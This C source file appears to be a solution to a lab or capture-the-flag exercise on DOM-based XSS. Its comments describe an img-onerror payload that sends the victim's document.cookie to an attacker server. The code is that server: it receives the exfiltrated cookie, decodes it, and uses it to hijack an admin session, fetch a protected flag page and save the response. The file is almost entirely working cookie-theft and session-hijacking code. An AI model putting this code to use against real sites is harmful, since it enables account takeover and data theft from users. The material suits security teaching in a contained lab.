/*
 * ex3_dom.c  --  Attacker server for the DOM-based XSS attack.
 *
 * Run from the attacker-server container (192.168.1.201).
 *
 * The DOM-based payload lives entirely in the URL fragment (after '#'), so it
 * is never sent to the web server; the page's own client-side JavaScript reads
 * the URL and renders it into the DOM, which runs our code. (Recall: a plain
 * <script> tag written via innerHTML/document.write does NOT execute in modern
 * browsers, so the payload uses an event-handler vector instead, e.g.
 * <img src=x onerror=...>.) The payload then sends us the victim's cookie.
 * This server:
 *   1. Listens on ATTACKER_PORT for the exfiltration request.
 *   2. The payload sends:  GET /?c=<url-encoded document.cookie> ...
 *      so we read it and extract + url-decode the stolen cookie.
 *   3. Using the stolen cookie, we GET the admin-only flag page from the web
 *      server (192.168.1.203:80).
 *   4. We write the raw HTTP response into OUTPUT_FILE.
 *
 * Compile (inside the attacker-server container):
 *   gcc -Wall -Wextra -Werror -Wconversion ex3_dom.c -o ex3_dom
 *
 * Notes:
 *   - No command-line arguments, no libcurl, no system()/execve().
 *   - Nothing is printed on the success path; exit code is 0 on success.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* ------------------------------------------------------------------------- */
/* Configuration                                                             */
/* ------------------------------------------------------------------------- */

/* Port the attacker server listens on (192.168.1.201:ATTACKER_PORT). */
#define ATTACKER_PORT 8080

/* Vulnerable web server that hosts the flag page. */
#define WEB_SERVER_IP   "192.168.1.203"
#define WEB_SERVER_PORT 80

/* Admin-only page whose content (the flag) we steal with the hijacked cookie. */
#define TARGET_PAGE "studentManagerDOMBASED.php"

/* Where the raw stolen page is written. */
#define OUTPUT_FILE "spoofed-dom.txt"

#define REQ_BUF_SIZE    8192
#define COOKIE_BUF_SIZE 4096
#define IO_BUF_SIZE     4096

/* ------------------------------------------------------------------------- */
/* Helpers                                                                   */
/* ------------------------------------------------------------------------- */

/* Create a TCP socket with the SO_REUSEADDR / SO_REUSEPORT options required
 * by the exercise. On any failure we print to stderr and exit(1). */
static int make_socket(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        fprintf(stderr, "socket() failed...\n");
        exit(1);
    }

    int opt = 1;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt)) < 0) {
        fprintf(stderr, "setsockopt(SO_REUSEADDR) failed...\n");
        close(fd);
        exit(1);
    }
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &opt, sizeof(opt)) < 0) {
        fprintf(stderr, "setsockopt(SO_REUSEPORT) failed...\n");
        close(fd);
        exit(1);
    }
    return fd;
}

/* Send the whole buffer, handling partial writes. Returns 0 on success. */
static int send_all(int fd, const char *buf, size_t len)
{
    size_t sent = 0;
    while (sent < len) {
        ssize_t n = send(fd, buf + sent, len - sent, 0);
        if (n < 0) {
            return -1;
        }
        sent += (size_t)n;
    }
    return 0;
}

/* Value of a single hex digit, or -1 if not a hex digit. */
static int hex_val(char c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

/* URL-decode src[0..src_len) into dst (NUL-terminated). Returns decoded len. */
static size_t url_decode(const char *src, size_t src_len,
                         char *dst, size_t dst_size)
{
    size_t di = 0;
    for (size_t si = 0; si < src_len && di + 1 < dst_size; si++) {
        char c = src[si];
        if (c == '%' && si + 2 < src_len) {
            int hi = hex_val(src[si + 1]);
            int lo = hex_val(src[si + 2]);
            if (hi >= 0 && lo >= 0) {
                dst[di++] = (char)((hi << 4) | lo);
                si += 2;
                continue;
            }
        }
        if (c == '+') {
            c = ' ';
        }
        dst[di++] = c;
    }
    dst[di] = '\0';
    return di;
}

/* Extract and url-decode the "c=" query parameter from the request line.
 * This matches the contract with the injected payload, which sends:
 *     GET /?c=<url-encoded document.cookie> HTTP/1.1
 * Returns 0 on success, -1 if no "c=" parameter was found. */
static int extract_cookie(const char *req, char *cookie, size_t cookie_size)
{
    const char *q = strchr(req, '?');
    if (q == NULL) {
        return -1;
    }
    const char *p = strstr(q, "c=");
    if (p == NULL) {
        return -1;
    }
    p += 2; /* skip "c=" */

    size_t len = 0;
    while (p[len] != '\0' && p[len] != '&' && p[len] != ' ' &&
           p[len] != '\r' && p[len] != '\n') {
        len++;
    }

    url_decode(p, len, cookie, cookie_size);
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Main                                                                      */
/* ------------------------------------------------------------------------- */

int main(void)
{
    /* --- 1. Listen for the victim's exfiltration request -------------- */
    int listen_fd = make_socket();

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons((uint16_t)ATTACKER_PORT);

    if (bind(listen_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        fprintf(stderr, "bind() failed...\n");
        close(listen_fd);
        exit(1);
    }
    if (listen(listen_fd, 1) < 0) {
        fprintf(stderr, "listen() failed...\n");
        close(listen_fd);
        exit(1);
    }

    int client_fd = accept(listen_fd, NULL, NULL);
    if (client_fd < 0) {
        fprintf(stderr, "accept() failed...\n");
        close(listen_fd);
        exit(1);
    }

    /* --- 2. Read the request and pull out the stolen cookie ---------- */
    char req[REQ_BUF_SIZE];
    ssize_t r = recv(client_fd, req, sizeof(req) - 1, 0);
    if (r <= 0) {
        fprintf(stderr, "recv() from victim failed...\n");
        close(client_fd);
        close(listen_fd);
        exit(1);
    }
    req[(size_t)r] = '\0';

    char cookie[COOKIE_BUF_SIZE];
    if (extract_cookie(req, cookie, sizeof(cookie)) != 0) {
        fprintf(stderr, "no cookie found in request...\n");
        close(client_fd);
        close(listen_fd);
        exit(1);
    }

    /* Reply to the victim's browser so the request completes cleanly. */
    const char *ok =
        "HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
    (void)send_all(client_fd, ok, strlen(ok));
    close(client_fd);
    close(listen_fd);

    /* --- 3. Use the stolen cookie to fetch the flag page -------------- */
    int web_fd = make_socket();

    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons((uint16_t)WEB_SERVER_PORT);
    if (inet_pton(AF_INET, WEB_SERVER_IP, &srv.sin_addr) != 1) {
        fprintf(stderr, "inet_pton() failed...\n");
        close(web_fd);
        exit(1);
    }
    if (connect(web_fd, (struct sockaddr *)&srv, sizeof(srv)) < 0) {
        fprintf(stderr, "connect() to web server failed...\n");
        close(web_fd);
        exit(1);
    }

    char request[REQ_BUF_SIZE];
    int len = snprintf(request, sizeof(request),
                       "GET /%s HTTP/1.1\r\n"
                       "Host: %s\r\n"
                       "Cookie: %s\r\n"
                       "Connection: close\r\n"
                       "\r\n",
                       TARGET_PAGE, WEB_SERVER_IP, cookie);
    if (len < 0 || (size_t)len >= sizeof(request)) {
        fprintf(stderr, "request too large...\n");
        close(web_fd);
        exit(1);
    }
    if (send_all(web_fd, request, (size_t)len) != 0) {
        fprintf(stderr, "send() to web server failed...\n");
        close(web_fd);
        exit(1);
    }

    /* --- 4. Read the full response and write it to the output file ---- */
    FILE *out = fopen(OUTPUT_FILE, "wb");
    if (out == NULL) {
        fprintf(stderr, "fopen() failed...\n");
        close(web_fd);
        exit(1);
    }

    char buf[IO_BUF_SIZE];
    ssize_t n;
    while ((n = recv(web_fd, buf, sizeof(buf), 0)) > 0) {
        fwrite(buf, 1, (size_t)n, out);
    }

    fclose(out);
    close(web_fd);
    return 0;
}
